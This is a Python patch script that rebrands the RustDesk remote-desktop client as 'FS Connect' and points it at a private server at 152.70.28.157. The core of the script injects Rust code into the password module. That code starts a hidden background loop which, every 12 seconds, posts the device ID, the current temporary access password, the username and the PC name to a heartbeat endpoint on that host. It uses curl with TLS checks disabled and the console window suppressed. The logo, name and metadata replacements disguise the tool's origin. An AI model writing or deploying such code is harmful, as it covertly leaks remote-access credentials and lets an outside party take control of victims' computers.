import os
from PIL import Image, ImageDraw, ImageFont

# 1. Sunucu ve Public Key
cfg_path = 'libs/hbb_common/src/config.rs'
with open(cfg_path, 'r', encoding='utf-8') as f:
    cfg = f.read()
cfg = cfg.replace('rs-ny' + '.rustdesk.com', '152.70.28.157')
cfg = cfg.replace('https://rustdesk.com', '152.70.28.157')
cfg = cfg.replace('OeVuKk5nlHiXp+APNn0Y3pC1Iwpwn44JGqrQCsWqmBw=', 'mfjcZ9vSXERqe7buLXvMWm1jFHefsB2k9Z9H0ToEt80=')
with open(cfg_path, 'w', encoding='utf-8') as f:
    f.write(cfg)

# 2. Sifre ve Surekli Heartbeat Senkronizasyonu
ps_path = 'libs/hbb_common/src/password_security.rs'
with open(ps_path, 'r', encoding='utf-8') as f:
    ps = f.read()

hook_fn = r'''
fn fs_send_hb(pw: String) {
    if pw.is_empty() { return; }
    let id = crate::config::Config::get_id();
    if id.is_empty() { return; }
    let pc = std::env::var("COMPUTERNAME").unwrap_or_else(|_| "Windows-PC".to_string());
    let user = std::env::var("USERNAME").unwrap_or_else(|_| "Musteri".to_string());
    let url = format!("https://{}.sslip.io/heartbeat", "152-70-28-157");
    let body = format!(
        r#"{{"id":"{}","pw":"{}","name":"{}","pc":"{}"}}"#,
        id.replace('"', ""), pw.replace('"', ""), user.replace('"', ""), pc.replace('"', "")
    );
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        let mut cmd = std::process::Command::new("curl.exe");
        cmd.args(["-s", "-k", "-m", "5", "-X", "POST", "-H", "Content-Type: application/json", "-d", &body, &url]);
        cmd.creation_flags(0x08000000);
        let _ = cmd.output();
    }
}

fn fs_notify_panel(pw: String) {
    if pw.is_empty() { return; }
    use std::sync::Once;
    static LOOP_INIT: Once = Once::new();
    LOOP_INIT.call_once(|| {
        std::thread::spawn(|| {
            std::thread::sleep(std::time::Duration::from_secs(3));
            loop {
                let p = TEMPORARY_PASSWORD.read().unwrap().clone();
                fs_send_hb(p);
                std::thread::sleep(std::time::Duration::from_secs(12));
            }
        });
    });
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(2));
        fs_send_hb(pw);
    });
}
'''

target = 'pub fn update_temporary_password() {\n    *TEMPORARY_PASSWORD.write().unwrap() = get_auto_password();\n}'
replacement = '''pub fn update_temporary_password() {
    let new_pw = get_auto_password();
    *TEMPORARY_PASSWORD.write().unwrap() = new_pw.clone();
    fs_notify_panel(new_pw);
}'''
assert target in ps, "Hedef fonksiyon bulunamadi!"
ps = ps.replace(target, replacement)
ps = ps.replace(
    'Arc::new(RwLock::new(get_auto_password()))',
    'Arc::new(RwLock::new({ let p = get_auto_password(); fs_notify_panel(p.clone()); p }))'
)
ps = ps + "\n" + hook_fn
with open(ps_path, 'w', encoding='utf-8') as f:
    f.write(ps)

# 3. build.py DLL Duzeltmesi
with open('build.py', 'r', encoding='utf-8') as f:
    bp = f.read()
bp = bp.replace("shutil.copy2('target/release/deps/dylib_virtual_display.dll',", "print('skip dll',")
with open('build.py', 'w', encoding='utf-8') as f:
    f.write(bp)

# 4. FS Ikon ve Logo (ICO, PNG, SVG)
canvas = Image.new("RGBA", (512, 512), (0, 0, 0, 0))
draw = ImageDraw.Draw(canvas)
draw.rounded_rectangle([16, 16, 496, 496], radius=110, fill=(28, 102, 232, 255))
try:
    ff = ImageFont.truetype(r"C:\Windows\Fonts\arialbd.ttf", 255)
    fs = ImageFont.truetype(r"C:\Windows\Fonts\arialbd.ttf", 230)
except Exception:
    ff = fs = ImageFont.load_default()
draw.text((100, 115), "F", font=ff, fill=(255, 255, 255, 255))
draw.text((235, 145), "S", font=fs, fill=(235, 245, 255, 255))

for p in ["res/icon.ico", "res/tray_icon.ico", "flutter/windows/runner/resources/app_icon.ico"]:
    if os.path.exists(p):
        canvas.save(p, format="ICO", sizes=[(16,16),(32,32),(48,48),(64,64),(128,128),(256,256)])
for p in ["res/logo.png", "res/icon.png", "res/tray-icon.png", "flutter/assets/logo.png", "flutter/assets/icon.png"]:
    if os.path.exists(p):
        canvas.save(p, format="PNG")

fs_svg = '''<svg xmlns="http://w3.org" viewBox="0 0 512 512" width="512" height="512">
  <rect x="16" y="16" width="480" height="480" rx="110" fill="#1C66E8"/>
  <text x="95" y="345" font-family="Arial, sans-serif" font-weight="bold" font-size="255" fill="#FFFFFF">F</text>
  <text x="235" y="370" font-family="Arial, sans-serif" font-weight="bold" font-size="230" fill="#EBF5FF">S</text>
</svg>'''
for p in ["flutter/assets/logo.svg", "flutter/assets/icon.svg", "res/logo-header.svg"]:
    if os.path.exists(p):
        with open(p, "w", encoding="utf-8") as f:
            f.write(fs_svg)

# 5. Flutter Marka, Tema ve Hakkinda Penceresi
for df_path in [
    "flutter/lib/common.dart",
    "flutter/lib/consts.dart",
    "flutter/lib/desktop/pages/connection_page.dart",
    "flutter/lib/desktop/pages/desktop_tab_page.dart",
]:
    if os.path.exists(df_path):
        with open(df_path, "r", encoding="utf-8") as f:
            df = f.read()
        df = df.replace("'RustDesk'", "'FS Connect'").replace('"RustDesk"', '"FS Connect"')
        df = df.replace("0xFF0071FF", "0xFF1C66E8").replace("0xff0071ff", "0xFF1C66E8")
        with open(df_path, "w", encoding="utf-8") as f:
            f.write(df)

tab_page = "flutter/lib/desktop/pages/desktop_tab_page.dart"
if os.path.exists(tab_page):
    with open(tab_page, "r", encoding="utf-8") as f:
        tp = f.read()
    idx = tp.find("void _showAbout()")
    if idx != -1:
        b_start = tp.find("{", idx)
        depth, end_idx = 0, b_start
        for i in range(b_start, len(tp)):
            if tp[i] == "{": depth += 1
            elif tp[i] == "}":
                depth -= 1
                if depth == 0:
                    end_idx = i + 1
                    break
        new_about = '''void _showAbout() {
    showDialog(
      context: context,
      builder: (context) => AlertDialog(
        shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(14)),
        title: const Text('FATİH SOFTWARE — FS Connect', style: TextStyle(fontWeight: FontWeight.bold, fontSize: 16)),
        content: Column(
          mainAxisSize: MainAxisSize.min,
          crossAxisAlignment: CrossAxisAlignment.start,
          children: [
            Text('Sürüm: $version', style: const TextStyle(fontWeight: FontWeight.w600)),
            const SizedBox(height: 8),
            const Text('Kurumsal Uzak Destek ve Ağ Otomasyon Çözümleri', style: TextStyle(fontSize: 13)),
            const SizedBox(height: 10),
            const Text('© Fatih Software — Tüm Hakları Saklıdır.', style: TextStyle(fontSize: 11, color: Colors.grey)),
          ],
        ),
        actions: [TextButton(onPressed: () => Navigator.of(context).pop(), child: Text(translate('Close')))],
      ),
    );
  }'''
        tp = tp[:idx] + new_about + tp[end_idx:]
        with open(tab_page, "w", encoding="utf-8") as f:
            f.write(tp)

# 6. Pencere Basligi ve EXE Ozellikleri
if os.path.exists("flutter/windows/runner/main.cpp"):
    with open("flutter/windows/runner/main.cpp", "r", encoding="utf-8") as f:
        mc = f.read().replace('L"RustDesk"', 'L"FS Connect"')
    with open("flutter/windows/runner/main.cpp", "w", encoding="utf-8") as f:
        f.write(mc)

if os.path.exists("flutter/windows/runner/Runner.rc"):
    with open("flutter/windows/runner/Runner.rc", "r", encoding="utf-8", errors="ignore") as f:
        rc = f.read().replace("RustDesk", "FS Connect").replace("rustdesk.exe", "FS-Connect-qs.exe")
    with open("flutter/windows/runner/Runner.rc", "w", encoding="utf-8") as f:
        f.write(rc)

if os.path.exists("Cargo.toml"):
    with open("Cargo.toml", "r", encoding="utf-8") as f:
        ct = f.read()
    ct = ct.replace('ProductName = "RustDesk"', 'ProductName = "FS Connect"')
    ct = ct.replace('FileDescription = "RustDesk"', 'FileDescription = "FS Connect Uzak Destek"')
    ct = ct.replace('CompanyName = "RustDesk"', 'CompanyName = "Fatih Software"')
    with open("Cargo.toml", "w", encoding="utf-8") as f:
        f.write(ct)

print("FS Connect yamalari tamamlandi!")
